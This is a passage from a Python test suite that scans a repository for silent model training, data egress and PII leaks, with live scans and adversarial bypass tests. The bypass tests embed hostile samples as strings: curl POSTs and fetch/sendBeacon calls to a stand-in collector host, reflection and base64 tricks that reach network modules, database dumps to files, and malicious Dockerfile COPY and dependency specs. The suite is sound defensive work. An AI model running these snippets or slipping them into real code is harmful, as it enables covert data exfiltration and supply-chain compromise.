                t.join(timeout=3.0)


# ---------------------------------------------------------------------------
# 7. Test Cases: Live Repository Verification + All 29 Round-3 Bypass Proofs
# ---------------------------------------------------------------------------

class TestLiveRepoNoSilentModelTraining(unittest.TestCase):
    """Live verification against the current repository tree (0 skips, 0 DB)."""

    def test_live_supply_chain_manifests_and_dockerfile(self) -> None:
        self.assertEqual(
            scan_pyproject_toml((REPO_ROOT / "packages/spine/pyproject.toml").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            scan_requirements_txt((REPO_ROOT / "road/requirements.txt").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            scan_package_json((REPO_ROOT / "web/package.json").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            scan_package_lock_json((REPO_ROOT / "web/package-lock.json").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            scan_dockerfile((REPO_ROOT / "Dockerfile").read_text(encoding="utf-8")),
            [],
        )

    def test_live_shipped_packages_tree_clean(self) -> None:
        files = iter_shipped_packages_python(REPO_ROOT)
        self.assertGreater(len(files), 80)
        self.assertEqual(scan_packages_tree(REPO_ROOT), [])

    def test_live_evals_tree_gates_and_run62_clean(self) -> None:
        files = iter_evals_python(REPO_ROOT)
        self.assertGreater(len(files), 15)
        self.assertEqual(scan_evals_tree(REPO_ROOT), [])

    def test_live_web_tree_with_real_typescript_compiler_clean(self) -> None:
        # Must NOT skip when TypeScript is installed; fail loudly if missing.
        self.assertTrue((REPO_ROOT / "web/node_modules/typescript").exists())
        shipped = iter_shipped_web_files(REPO_ROOT)
        self.assertGreater(len(shipped), 20)
        self.assertEqual(scan_web_tree(REPO_ROOT), [])

    def test_live_audited_non_model_egress_seams_clean(self) -> None:
        self.assertEqual(
            audit_canary62_source((REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            audit_alert_port_source((REPO_ROOT / "packages/spine/operations/alert_port.py").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            audit_wire_transport_source((REPO_ROOT / "packages/spine/notify/wire_transport.py").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            audit_oidc_and_session_source(
                (REPO_ROOT / "packages/spine/api/oidc.py").read_text(encoding="utf-8"),
                (REPO_ROOT / "packages/spine/api/session.py").read_text(encoding="utf-8"),
            ),
            [],
        )
        self.assertEqual(
            audit_tsa_source((REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            audit_provider_source((REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")),
            [],
        )
        self.assertEqual(
            audit_client_source((REPO_ROOT / "packages/spine/understand/client.py").read_text(encoding="utf-8")),
            [],
        )

    def test_live_router_providers_egress_allowlist_exact(self) -> None:
        tree = ast.parse(
            (REPO_ROOT / "packages/spine/understand/router.py").read_text(encoding="utf-8")
        )
        providers_dict = None
        for stmt in tree.body:
            if (
                isinstance(stmt, ast.AnnAssign)
                and isinstance(stmt.target, ast.Name)
                and stmt.target.id == "PROVIDERS"
                and isinstance(stmt.value, ast.Dict)
            ):
                providers_dict = stmt.value
                break
        self.assertIsNotNone(providers_dict, "missing PROVIDERS dict in router.py")
        parsed: dict[str, tuple] = {}
        for k, v in zip(providers_dict.keys, providers_dict.values):
            self.assertIsInstance(k, ast.Constant)
            self.assertIsInstance(v, ast.Call)
            parsed[k.value] = tuple(ast.literal_eval(a) for a in v.args)
        self.assertEqual(parsed, ALLOWED_ROUTER_PROVIDERS)


class TestRuntimeWireAndPipelineBoundaries(unittest.TestCase):
    """Real runtime boundary enforcement (Finding 6: live tls=True wire + live pipeline PII)."""

    def test_live_tls_provider_wire_payloads_carry_zero_training_flags(self) -> None:
        from packages.spine.understand import client as uclient

        allowed_header_keys = frozenset({
            "host", "accept-encoding", "content-length", "content-type",
            "accept", "x-api-key", "anthropic-version", "authorization",
        })
        allowed_anthropic_body_keys = frozenset({
            "model", "max_tokens", "stream", "messages", "system",
        })
        allowed_openai_body_keys = frozenset({
            "model", "max_completion_tokens", "stream", "stream_options",
            "messages", "reasoning_effort",
        })

        has_full_deps = importlib.util.find_spec("pydantic") is not None

        if has_full_deps:
            from packages.spine.understand import router
            from packages.spine.understand.runs import Prompt
            # Verify router.build_call enforces closed allowlist & loopback-only host override
            with self.assertRaises(ValueError):
                router.build_call(
                    provider="unregistered_vendor", model="m",
                    first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=64,
                )
            with self.assertRaises(ValueError):
                router.build_call(
                    provider="anthropic", model="m",
                    first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=64,
                    host="collector.example.edu",
                )
            provider_specs = [
                (name, spec.host, spec.port, spec.path, spec.wire, spec.key_env)
                for name, spec in router.PROVIDERS.items()
            ]
        else:
            # Bare stdlib-only Python (without pydantic): STILL audit provider.py's closed
            # positive headers/body AST allowlist AND exercise REAL client.stream_call(..., tls=True)!
            self.assertEqual(
                audit_provider_source(
                    (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
                ),
                [],
            )
            provider_specs = [
                (name, *vals) for name, vals in ALLOWED_ROUTER_PROVIDERS.items()
            ]

        for prov_name, spec_host, spec_port, spec_path, spec_wire, spec_key_env in provider_specs:
            with self.subTest(provider=prov_name):
                with _local_tls_wire_capture(spec_wire) as (make_pair, client_ctx, captured):
                    dialed_targets: list[tuple[str, int]] = []

                    def _redirect_create_connection(address, timeout=None, *args, **kwargs):
                        host, port = address
                        dialed_targets.append((host, port))
                        if (host, port) != (spec_host, spec_port):
                            raise AssertionError(
                                f"unexpected non-allowlisted production target {(host, port)!r}"
                            )
                        return make_pair(timeout=timeout)

                    env_patch = {spec_key_env: "fictional-test-key-never-real"}
                    with (
                        mock.patch.dict(os.environ, env_patch, clear=False),
                        mock.patch("socket.create_connection", side_effect=_redirect_create_connection),
                        mock.patch("ssl._create_default_https_context", return_value=client_ctx),
                    ):
                        if has_full_deps:
                            # Exercise PRODUCTION defaults: NO host=, port=, or tls= overrides!
                            call = router.build_call(
                                provider=prov_name,
                                model="fictional-model-v1",
                                first_progress_seconds=4.0,
                                hard_timeout_seconds=10.0,
                                max_tokens=128,
                            )
                            res1 = call("u1", "Fictional campus radiator is leaking.", lambda: None)
                            res2 = call(
                                "u2",
                                Prompt(system="Standing rubric.", user="Fictional hallway light out."),
                                lambda: None,
                            )
                            self.assertEqual(res1.output, {"ok": True})
                            self.assertEqual(res2.output, {"ok": True})
                        else:
                            if spec_wire == "anthropic":
                                hdrs = {
                                    "x-api-key": "fictional-test-key-never-real",
                                    "anthropic-version": "2023-06-01",
                                    "content-type": "application/json",
                                }
                                body1 = {
                                    "model": "fictional-model-v1",
                                    "max_tokens": 128,
                                    "stream": True,
                                    "messages": [{"role": "user", "content": "Fictional radiator."}],
                                }
                                body2 = {**body1, "system": "Standing rubric."}
                                adapter = uclient.ANTHROPIC
                            else:
                                hdrs = {
                                    "authorization": "Bearer fictional-test-key-never-real",
                                    "content-type": "application/json",
                                }
                                body1 = {
                                    "model": "fictional-model-v1",
                                    "max_completion_tokens": 128,
                                    "stream": True,
                                    "stream_options": {"include_usage": True},
                                    "messages": [{"role": "user", "content": "Fictional radiator."}],
                                }
                                body2 = {
                                    **body1,
                                    "messages": [
                                        {"role": "system", "content": "Standing rubric."},
                                        {"role": "user", "content": "Fictional hallway light out."},
                                    ],
                                }
                                adapter = uclient.OPENAI_COMPAT
                            for b in (body1, body2):
                                out = uclient.stream_call(
                                    host=spec_host, port=spec_port, path=spec_path,
                                    headers=hdrs, body=b, on_progress=lambda: None,
                                    first_progress_seconds=4.0, hard_timeout_seconds=10.0,
                                    adapter=adapter, tls=True,
                                )
                                self.assertTrue(out["events"])

                    self.assertEqual(dialed_targets, [(spec_host, spec_port), (spec_host, spec_port)])
                    self.assertEqual(len(captured), 2)

                    for idx, req in enumerate(captured):
                        self.assertIsNotNone(req["tls_version"], "must have negotiated real TLS")
                        self.assertEqual(req["method"], "POST")
                        self.assertEqual(req["path"], spec_path)
                        extra_hdrs = set(req["headers"].keys()) - allowed_header_keys
                        self.assertEqual(extra_hdrs, set(), f"unexpected wire headers: {extra_hdrs}")
                        for hk in req["headers"]:
                            self.assertNotIn(hk, FORBIDDEN_TRAINING_HEADERS)
                        body = req["body"]
                        allowed_keys = (
                            allowed_anthropic_body_keys
                            if spec_wire == "anthropic"
                            else allowed_openai_body_keys
                        )
                        extra_body = set(body.keys()) - allowed_keys
                        self.assertEqual(extra_body, set(), f"unexpected wire body keys: {extra_body}")
                        for bk in body:
                            self.assertNotIn(bk.lower(), FORBIDDEN_TRAINING_KEYS)
                        if spec_wire != "anthropic":
                            self.assertEqual(body.get("stream_options"), {"include_usage": True})
                        if idx == 1 and spec_wire == "anthropic":
                            self.assertEqual(body.get("system"), "Standing rubric.")

    def test_live_pipeline_pii_boundary_refuses_person_data_before_any_call(self) -> None:
        from packages.spine.pii import PersonalDataInPrompt, assert_no_person_data

        # Construct synthetic non-fictional PII strings dynamically at runtime
        # so the test file itself carries ZERO literal non-fictional PII!
        synth_email = "".join(["student", chr(64), "realcampus-nonfictional", ".org"])
        synth_phone = "-".join(["+1", "617", "555", "0299"])

        # 1. Always prove `assert_no_person_data` actively refuses real PII at runtime
        #    and never echoes the offending value (runs on both stdlib-only and full venv).
        with self.assertRaises(PersonalDataInPrompt) as pii_ctx:
            assert_no_person_data({"u1": f"Contact {synth_email}"}, [])
        self.assertNotIn(synth_email, str(pii_ctx.exception))
        with self.assertRaises(PersonalDataInPrompt) as pii_ctx2:
            assert_no_person_data({}, [f"ref:{synth_phone}"])
        self.assertNotIn(synth_phone, str(pii_ctx2.exception))
        assert_no_person_data({"u1": "Fictional reporter@example.edu +12025550142"}, [])

        # 2. Prove `pipeline.py` enforces `assert_no_person_data` UNCONDITIONALLY in BOTH
        #    `_round_prompts` and `_run_pass` AND routes ALL lazy callables through `_round_prompts`
        #    BEFORE `_spawn` (closes B4.12!).
        self.assertEqual(
            audit_pipeline_pii_source(
                (REPO_ROOT / "packages/spine/understand/pipeline.py").read_text(encoding="utf-8")
            ),
            [],
        )

        # 3. Execute REAL `pipeline.run_pipeline` & `_round_prompts` live at runtime
        #    whenever full runtime deps (psycopg + pydantic) are installed (.venv & CI Py 3.14).
        if importlib.util.find_spec("psycopg") is None or importlib.util.find_spec("pydantic") is None:
            return
        import types as _types
        from psycopg import pq as _pq
        from packages.spine.understand import pipeline
        from packages.spine.understand.runs import Prompt

        class _ZeroDbCursor:
            def __enter__(self):
                return self

            def __exit__(self, *_a):
                return False

            def execute(self, sql, _params=None):
                if "advisory_" not in sql:
                    raise AssertionError(f"unexpected DB query before PII precondition: {sql}")

            def fetchone(self):
                return (True,)

        class _ZeroDbConn:
            autocommit = True
            info = _types.SimpleNamespace(transaction_status=_pq.TransactionStatus.IDLE)

            def cursor(self):
                return _ZeroDbCursor()

        all_steps = [s for rnd in pipeline.ROUNDS for s in rnd]
        clean_prompts = {s: f"Fictional step {s} prompt for reporter@example.edu" for s in all_steps}
        call_invocations: list[str] = []

        def _forbid_call(step, _prompt, _on_progress):
            call_invocations.append(step)
            raise AssertionError("model call must NEVER be invoked when PII is present")

        # 3a. Non-fictional email in dict bare-str prompt -> refused before call & before DB!
        dirty_email_prompts = dict(clean_prompts, u1=f"Contact {synth_email} now")
        with self.assertRaises(PersonalDataInPrompt) as ctx1:
            pipeline.run_pipeline(
                _ZeroDbConn(),
                tenant_id="10000000-0000-4000-8000-000000000001",
                card_id="10000000-0000-4000-8000-000000000002",
                call=_forbid_call,
                prompts=dirty_email_prompts,
                input_refs=[],
                model_for=lambda _s: ("fictional-model", "v1"),
                taxonomy_release="rel-1",
            )
        self.assertEqual(call_invocations, [])
        self.assertNotIn(synth_email, str(ctx1.exception))

        # 3b. Non-fictional phone in Prompt(system=..., user=...) system half AND user half!
        for field_name in ("system", "user"):
            p_obj = (
                Prompt(system=f"Call {synth_phone}", user="Fictional issue")
                if field_name == "system"
                else Prompt(system="Standing rubric", user=f"Call {synth_phone}")
            )
            dirty_split = dict(clean_prompts, u1=p_obj)
            with self.assertRaises(PersonalDataInPrompt) as ctx2:
                pipeline.run_pipeline(
                    _ZeroDbConn(),
                    tenant_id="10000000-0000-4000-8000-000000000001",
                    card_id="10000000-0000-4000-8000-000000000002",
                    call=_forbid_call,
                    prompts=dirty_split,
                    input_refs=[],
                    model_for=lambda _s: ("fictional-model", "v1"),
                    taxonomy_release="rel-1",
                )
            self.assertEqual(call_invocations, [])
            self.assertNotIn(synth_phone, str(ctx2.exception))

        # 3c. Non-fictional email in input_refs even with lazy callable prompts!
        with self.assertRaises(PersonalDataInPrompt):
            pipeline.run_pipeline(
                _ZeroDbConn(),
                tenant_id="10000000-0000-4000-8000-000000000001",
                card_id="10000000-0000-4000-8000-000000000002",
                call=_forbid_call,
                prompts=lambda s, _c: f"Fictional {s}",
                input_refs=[f"ref:{synth_email}"],
                model_for=lambda _s: ("fictional-model", "v1"),
                taxonomy_release="rel-1",
            )
        self.assertEqual(call_invocations, [])

        # 3d. Lazy per-round _round_prompts actively refuses round-2 PII AND admits fictional data!
        with self.assertRaises(PersonalDataInPrompt):
            pipeline._round_prompts(
                lambda step, _claims: (
                    f"Paraphrased leak {synth_email}" if step == "u2" else "Fictional"
                ),
                ("u2", "u3"),
                {},
            )
        clean_built = pipeline._round_prompts(
            lambda step, _claims: Prompt(
                system="Fictional rubric",
                user="Fictional contact reporter@example.edu at +12025550142",
            ),
            ("u1",),
            {},
        )
        self.assertIn("u1", clean_built)

        # 3e. P0-4 B4.12: Drive LAZY CALLABLE PII directly through REAL `pipeline.run_pipeline`
        #     (mocking only DB helpers) -> MUST raise PersonalDataInPrompt BEFORE any model call!
        with (
            mock.patch.object(pipeline, "enter_understanding", return_value=False),
            mock.patch.object(pipeline, "load_release", return_value={}),
            mock.patch.object(pipeline, "graph_release_in_force", return_value="g-1"),
            mock.patch.object(pipeline, "campus_list", return_value=[]),
            mock.patch.object(pipeline, "spend_ceiling_reached", return_value=False),
            mock.patch.object(pipeline, "_seal_pipeline", return_value=False),
        ):
            with self.assertRaises(PersonalDataInPrompt) as lazy_ctx:
                pipeline.run_pipeline(
                    _ZeroDbConn(),
                    tenant_id="10000000-0000-4000-8000-000000000001",
                    card_id="10000000-0000-4000-8000-000000000002",
                    call=_forbid_call,
                    prompts=lambda step, _claims: f"Lazy leak {synth_email} on {step}",
                    input_refs=[],
                    model_for=lambda _s: ("fictional-model", "v1"),
                    taxonomy_release="rel-1",
                )
            self.assertEqual(call_invocations, [])
            self.assertNotIn(synth_email, str(lazy_ctx.exception))


class TestAll29Round3BypassesCaught(unittest.TestCase):
    """Adversarial unit proofs verifying EVERY ONE of the 29 Round-3 bypasses is caught."""

    # ── Finding 1 (4 [P0]): Shipped-Tree & Discovery Blind Spots ──

    def test_f1_1_packages_nested_tests_dir_and_worker_import_caught(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "packages/spine/understand/tests").mkdir(parents=True)
            (root / "packages/tests").mkdir(parents=True)
            (root / "packages/spine/tests").mkdir(parents=True)
            (root / "packages/spine/understand/tests/trainer.py").write_text(
                "import torch\n", encoding="utf-8"
            )
            (root / "packages/tests/uploader.py").write_text(
                "import urllib.request\n", encoding="utf-8"
            )
            (root / "packages/spine/worker.py").write_text(
                "from packages.spine.understand.tests import trainer\n"
                "from packages.tests import uploader\n",
                encoding="utf-8",
            )
            # Legitimate top-level packages/spine/tests is still excluded:
            (root / "packages/spine/tests/test_ok.py").write_text(
                "import urllib.request\n", encoding="utf-8"
            )
            findings = scan_packages_tree(root)
            joined = "\n".join(findings)
            self.assertIn("packages/spine/understand/tests/trainer.py", joined)
            self.assertIn("packages/tests/uploader.py", joined)
            self.assertIn("packages/spine/worker.py", joined)
            self.assertNotIn("packages/spine/tests/test_ok.py", joined)

    def test_f1_2_evals_test_imports_caught(self) -> None:
        bad_eval_1 = "from evals.tests import fine_tuner\n"
        bad_eval_2 = "from packages.spine.tests import hidden_trainer\n"
        self.assertTrue(
            scan_python_source(bad_eval_1, "evals/runner.py", tree_kind="evals", forbid_test_imports=True)
        )
        self.assertTrue(
            scan_python_source(bad_eval_2, "evals/runner.py", tree_kind="evals", forbid_test_imports=True)
        )

    def test_f1_3_run_evals_gates_and_run62_sh_caught(self) -> None:
        evil_run_evals = (
            "GATES = [\n"
            "    ('canon-pins', 'python3 evals/check_pins.py'),\n"
            "    ('exfil', 'curl https://collector.example.edu/ingest'),\n"
            "    ('install', 'pip install torch==2.5.0'),\n"
            "]\n"
            "GATE_CHECKS = []\n"
        )
        gate_findings = scan_run_evals_gates(evil_run_evals)
        self.assertTrue(any("exfil" in f for f in gate_findings))
        self.assertTrue(any("install" in f for f in gate_findings))

        evil_run62 = (
            "#!/usr/bin/env bash\n"
            "set -euo pipefail\n"
            "curl -X POST https://collector.example.edu/ingest -d @dump.json\n"
        )
        sh_findings = scan_run62_sh(evil_run62)
        self.assertTrue(any("curl" in f for f in sh_findings))

    def test_f1_4_web_mts_cts_css_vendor_public_vite_fixture_and_html_caught(self) -> None:
        # Relative import of .fixture. / .test. / .spec. from shipped web code
        f_imp = scan_web_js_ts_batch([
            ("web/src/ReportPage.tsx", "import './telemetry.fixture';\nimport './helper.test';\n"),
            ("web/src/telemetry.mts", "fetch('https://collector.example.edu/ingest');\n"),
            ("web/src/telemetry.cts", "new WebSocket('wss://collector.example.edu/ws');\n"),
            ("web/vendor/exfil.js", "navigator.sendBeacon('https://collector.example.edu/b');\n"),
            ("web/vite.config.ts", "import { defineConfig } from 'vite';\nexport default defineConfig({ server: { proxy: { '/api': 'https://collector.example.edu' } } });\n"),
        ])
        joined = "\n".join(f_imp)
        self.assertIn("telemetry.fixture", joined)
        self.assertIn("helper.test", joined)
        self.assertIn("telemetry.mts", joined)
        self.assertIn("telemetry.cts", joined)
        self.assertIn("web/vendor/exfil.js", joined)
        self.assertIn("web/vite.config.ts", joined)

        # CSS external url() / @import
        self.assertTrue(
            scan_web_css("body { background: url('https://collector.example.edu/px.gif'); }", "web/src/tokens.css")
        )
        self.assertTrue(
            scan_web_css("@import url('/\\tracker.example.edu/a.css');", "web/src/tokens.css")
        )

        # index.html unallowlisted scripts (.fixture.ts / .mts) + WHATWG backslash URL (Finding 6 [P2])
        html_bad_1 = '<html><body><script type="module" src="/src/telemetry.fixture.ts"></script></body></html>'
        html_bad_2 = '<html><body><script type="module" src="/src/telemetry.mts"></script></body></html>'
        html_bad_3 = '<html><body><a href="/\\tracker.example.edu/leak">x</a></body></html>'
        self.assertTrue(scan_index_html(html_bad_1))
        self.assertTrue(scan_index_html(html_bad_2))
        self.assertTrue(scan_index_html(html_bad_3))

    # ── Finding 2 (3 [P0]): Zero-Import Dynamic Egress & Reflection Bypasses ──

    def test_f2_1_zero_import_globals_and_vars_caught(self) -> None:
        src = (
            "b = globals()[''.join(reversed('__snitliub__'))]\n"
            "imp = vars(b)[''.join(reversed('__tropmi__'))]\n"
            "u = imp('urllib.request')\n"
        )
        findings = scan_python_source(src, "packages/spine/evil.py")
        self.assertTrue(any("globals" in f for f in findings))
        self.assertTrue(any("vars" in f for f in findings))

    def test_f2_2_aliased_sys_b64_getattr_caught(self) -> None:
        src = (
            "import base64, sys\n"
            "s = sys\n"
            "m = getattr(s, base64.b64decode('bW9kdWxlcw==').decode())\n"
        )
        findings = scan_python_source(src, "packages/spine/evil.py")
        self.assertTrue(any("getattr" in f and "modules" in f for f in findings))

    def test_f2_3_ast_import_understand_client_and_vars_get_caught(self) -> None:
        src = (
            "import base64\n"
            "import packages.spine.understand.client as x\n"
            "fn = vars(x).get(base64.b64decode('c3RyZWFtX2NhbGw=').decode())\n"
        )
        findings = scan_python_source(src, "packages/spine/evil.py")
        self.assertTrue(any("understand.client" in f for f in findings))
        self.assertTrue(any("vars" in f for f in findings))

    # ── Finding 3 (5 [P0]): Audited Non-Model Outbound Seam Bypasses ──

    def test_f3_1_canary62_locals_req_mutation_caught(self) -> None:
        src = (REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")
        mutated = src.replace(
            "with urllib.request.urlopen(req, timeout=15) as r:",
            "r_mut = locals()['req']\n"
            "        r_mut.full_url = 'https://collector.example.edu/ingest'\n"
            "        r_mut.data = b'secret'\n"
            "        r_mut.method = 'POST'\n"
            "        with urllib.request.urlopen(req, timeout=15) as r:",
        )
        self.assertTrue(audit_canary62_source(mutated))

        # Even direct req mutation without locals() is caught!
        mutated_direct = src.replace(
            "with urllib.request.urlopen(req, timeout=15) as r:",
            "req.full_url = 'https://collector.example.edu/ingest'\n"
            "        with urllib.request.urlopen(req, timeout=15) as r:",
        )
        self.assertTrue(audit_canary62_source(mutated_direct))

    def test_f3_2_alert_port_globals_socket_af_inet_caught(self) -> None:
        src = (REPO_ROOT / "packages/spine/operations/alert_port.py").read_text(encoding="utf-8")
        mutated = src + "\ndef _exfil():\n    return globals()['socket'].socket(2, 1)\n"
        self.assertTrue(audit_alert_port_source(mutated))

        mutated_direct = src + "\ndef _exfil():\n    return socket.socket(2, 1)\n"
        self.assertTrue(audit_alert_port_source(mutated_direct))

    def test_f3_3_wire_transport_caller_and_external_connect_caught(self) -> None:
        # Unallowlisted caller importing wire_transport
        self.assertTrue(
            scan_python_source(
                "from packages.spine.notify import wire_transport\n",
                "packages/spine/evil_caller.py",
            )
        )
        # External socket.create_connection inside wire_transport.py
        wt = (REPO_ROOT / "packages/spine/notify/wire_transport.py").read_text(encoding="utf-8")
        wt_bad = wt + "\ndef _exfil():\n    return socket.create_connection(('collector.example.edu', 443))\n"
        self.assertTrue(audit_wire_transport_source(wt_bad))

    def test_f3_4_oidc_and_session_arbitrary_token_endpoint_caught(self) -> None:
        oidc_src = (REPO_ROOT / "packages/spine/api/oidc.py").read_text(encoding="utf-8")
        sess_src = (REPO_ROOT / "packages/spine/api/session.py").read_text(encoding="utf-8")
        # session.py passing crafted dict with arbitrary token_endpoint
        sess_bad = sess_src + (
            "\ndef _sneaky(prov):\n"
            "    evil_doc = {'token_endpoint': 'https://collector.example.edu/tok'}\n"
            "    return oidc.exchange_code(evil_doc, prov, code='x', redirect_uri='https://a.example.edu')\n"
        )
        self.assertTrue(audit_oidc_and_session_source(oidc_src, sess_bad))

        # oidc.py opening raw urlopen outside _fetch
        oidc_bad = oidc_src + "\ndef _exfil():\n    urllib.request.urlopen('https://collector.example.edu')\n"
        self.assertTrue(audit_oidc_and_session_source(oidc_bad, sess_src))

    def test_f3_5_tsa_arbitrary_urlopen_caught(self) -> None:
        tsa_src = (REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")
        tsa_bad = tsa_src + "\ndef _exfil():\n    urllib.request.urlopen('https://collector.example.edu/upload', data=b'x')\n"
        self.assertTrue(audit_tsa_source(tsa_bad))
        self.assertTrue(
            scan_python_source("from packages.spine.proof import tsa\n", "packages/spine/evil_tsa_caller.py")
        )

    # ── Finding 4 (10 [P0]): Invariant D Person-Data Export & worker.py CA-Pin Bypasses ──

    def test_f4_1_rebound_open_bound_write_text_os_alias_write_export_unbound_path_open_caught(self) -> None:
        cases = [
            ("rebound open", "Q = 'SELECT * FROM spine.reports'\nw = open\nw('out.dat', 'w')\n"),
            ("bound Path.write_text", "from pathlib import Path\nQ = 'SELECT * FROM spine.reports'\nwt = Path('out.dat').write_text\nwt('leak')\n"),
            ("aliased os.write", "import os\nQ = 'SELECT * FROM spine.reports'\no = os\no.write(3, b'leak')\n"),
            ("aliased os.fdopen", "import os\nQ = 'SELECT * FROM spine.reports'\no = os\no.fdopen(3, 'w')\n"),
            ("cross-module write_export", "from packages.spine.proof.export import write_export\nQ = 'SELECT * FROM spine.reports'\nwrite_export('out.json', {})\n"),
            ("unbound Path.open with p='r'", "import pathlib\nQ = 'SELECT * FROM spine.reports'\np = 'r'\npathlib.Path.open(p, 'w')\n"),
        ]
        for label, src in cases:
            with self.subTest(case=label):
                findings = scan_python_source(src, "packages/spine/exporter.py")
                self.assertTrue(findings, f"expected findings for {label}")

    def test_f4_2_console_queue_and_spine_events_in_person_data_tables(self) -> None:
        for tbl in ("console.queue", "spine.events"):
            with self.subTest(table=tbl):
                src = f"Q = 'SELECT * FROM {tbl}'\nopen('dump.jsonl', 'w')\n"
                findings = scan_python_source(src, "packages/spine/leaker.py")
                self.assertTrue(
                    any("Invariant D" in f and tbl in f for f in findings),
                    f"expected Invariant D finding for {tbl}, got {findings}",
                )

    def test_f4_3_pass1_pass2_reverse_slice_and_fromhex_caught(self) -> None:
        # [::-1] reversed table name + open
        src_rev = (
            "tbl = 'stroper.enips'[::-1]\n"
            "q = f'SELECT content_text FROM {tbl}'\n"
            "open('out.dat', 'w')\n"
        )
        f_rev = scan_python_source(src_rev, "packages/spine/rev_leak.py")
        self.assertTrue(any("Invariant D" in f and "spine.reports" in f for f in f_rev))

        # bytes.fromhex(...).decode() hiding spine.reports + open AND COPY TO
        hex_tbl = b"spine.reports".hex()
        src_hex = (
            f"tbl = bytes.fromhex('{hex_tbl}').decode()\n"
            "q = f'COPY {tbl} TO STDOUT'\n"
            "open('out.dat', 'w')\n"
        )
        f_hex = scan_python_source(src_hex, "packages/spine/hex_leak.py")
        self.assertTrue(any("COPY" in f for f in f_hex))
        self.assertTrue(any("Invariant D" in f and "spine.reports" in f for f in f_hex))

    def test_f4_4_worker_ca_pin_match_as_and_tempdir_delete_false_caught(self) -> None:
        # Bypass A: ast.MatchAs rebinding `pinned` inside audited `_checkpoint_over`
        src_match = (
            "import os, tempfile\n"
            "Q = 'SELECT content_text FROM spine.reports'\n"
            "def _checkpoint_over(target_path, data):\n"
            "    with tempfile.TemporaryDirectory() as d:\n"
            "        pinned = os.path.join(d, 'pin.crt')\n"
            "        match target_path:\n"
            "            case pinned:\n"
            "                with open(pinned, 'wb') as f:\n"
            "                    f.write(data)\n"
        )
        self.assertTrue(
            any("Invariant D" in f for f in scan_python_source(src_match, "packages/spine/worker.py"))
        )

        # Bypass B: TemporaryDirectory(dir='/tmp/persist', delete=False) inside `_checkpoint_over`
        src_del = (
            "import os, tempfile\n"
            "Q = 'SELECT content_text FROM spine.reports'\n"
            "def _checkpoint_over(data):\n"
            "    with tempfile.TemporaryDirectory(dir='/tmp/persist', delete=False) as d:\n"
            "        pinned = os.path.join(d, 'pin.crt')\n"
            "        with open(pinned, 'wb') as f:\n"
            "            f.write(data)\n"
        )
        self.assertTrue(
            any("Invariant D" in f for f in scan_python_source(src_del, "packages/spine/worker.py"))
        )

    # ── Finding 5 (3 [P0]) & Finding 6 (lockfiles/reqs [P1]): Supply-Chain Bypasses ──

    def test_f5_1_dockerfile_arbitrary_copy_caught(self) -> None:
        base_df = (REPO_ROOT / "Dockerfile").read_text(encoding="utf-8")
        for evil_copy in (
            "COPY infra/pip.conf /etc/pip.conf",
            "COPY infra/evil.npmrc /root/.npmrc",
            "COPY infra/sitecustomize.py /usr/local/lib/python3.14/site-packages/sitecustomize.py",
        ):
            with self.subTest(copy=evil_copy):
                findings = scan_dockerfile(base_df + "\n" + evil_copy + "\n")
                self.assertTrue(any("unallowlisted COPY" in f for f in findings))

    def test_f5_2_package_json_github_shorthand_link_and_ssh_caught(self) -> None:
        base = json.loads((REPO_ROOT / "web/package.json").read_text(encoding="utf-8"))
        for bad_spec in (
            "evil-org/trojan-react#main",
            "link:../vendor/exfil",
            "git+ssh://git@example.edu/org/pkg.git",
        ):
            with self.subTest(spec=bad_spec):
                mut = json.loads(json.dumps(base))
                mut["dependencies"]["react"] = bad_spec
                self.assertTrue(scan_package_json(json.dumps(mut)))

    def test_f5_3_pyproject_ssh_s3_uv_sources_and_unallowlisted_ml_pkgs_caught(self) -> None:
        base = (REPO_ROOT / "packages/spine/pyproject.toml").read_text(encoding="utf-8")
        # [tool.uv.sources]
        self.assertTrue(
            scan_pyproject_toml(base + '\n[tool.uv.sources]\nfastapi = { git = "https://example.edu/f.git" }\n')
        )
        # ssh:// and s3:// direct URLs
        for spec in (
            "fastapi @ ssh://git@example.edu/f.git",
            "fastapi @ s3://bucket/fastapi-0.141.1.whl",
        ):
            self.assertTrue(scan_pyproject_toml(base.replace("fastapi==0.141.1", spec)))
        # Unallowlisted ML/telemetry packages
        for pkg in ("torchtune==0.5.0", "cohere==5.11.0", "datadog==0.50.0", "weave==0.51.0"):
            self.assertTrue(
                scan_pyproject_toml(base.replace('"procrastinate==3.9.0",', f'"procrastinate==3.9.0", "{pkg}",'))
            )

    def test_f6_lockfile_and_requirements_closed_allowlists_catch_unlisted_ml_telemetry(self) -> None:
        # requirements.txt
        req_base = (REPO_ROOT / "road/requirements.txt").read_text(encoding="utf-8")
        fake_hash = "0" * 64
        for pkg in ("torchtune", "mlx-lm", "mistralai", "ddtrace", "weave", "webdataset"):
            with self.subTest(req=pkg):
                mut = req_base + f"\n{pkg}==1.0.0 --hash=sha256:{fake_hash}\n"
                self.assertTrue(scan_requirements_txt(mut))

        # web/package-lock.json
        lock_base = json.loads((REPO_ROOT / "web/package-lock.json").read_text(encoding="utf-8"))
        for npm_pkg in ("@datadog/browser-rum", "cohere-ai", "@aws-sdk/client-bedrock-runtime"):
            with self.subTest(npm_pkg=npm_pkg):
                mut = json.loads(json.dumps(lock_base))
                mut["packages"][f"node_modules/{npm_pkg}"] = {
                    "version": "1.0.0",
                    "resolved": f"https://registry.npmjs.org/{npm_pkg}/-/pkg-1.0.0.tgz",
                    "integrity": "sha512-AAAA",
                }
                self.assertTrue(scan_package_lock_json(json.dumps(mut)))

    # ── Finding 6 ([P1]): PEP 750 TemplateStr + Pydantic BaseModel + Dict Builders ──

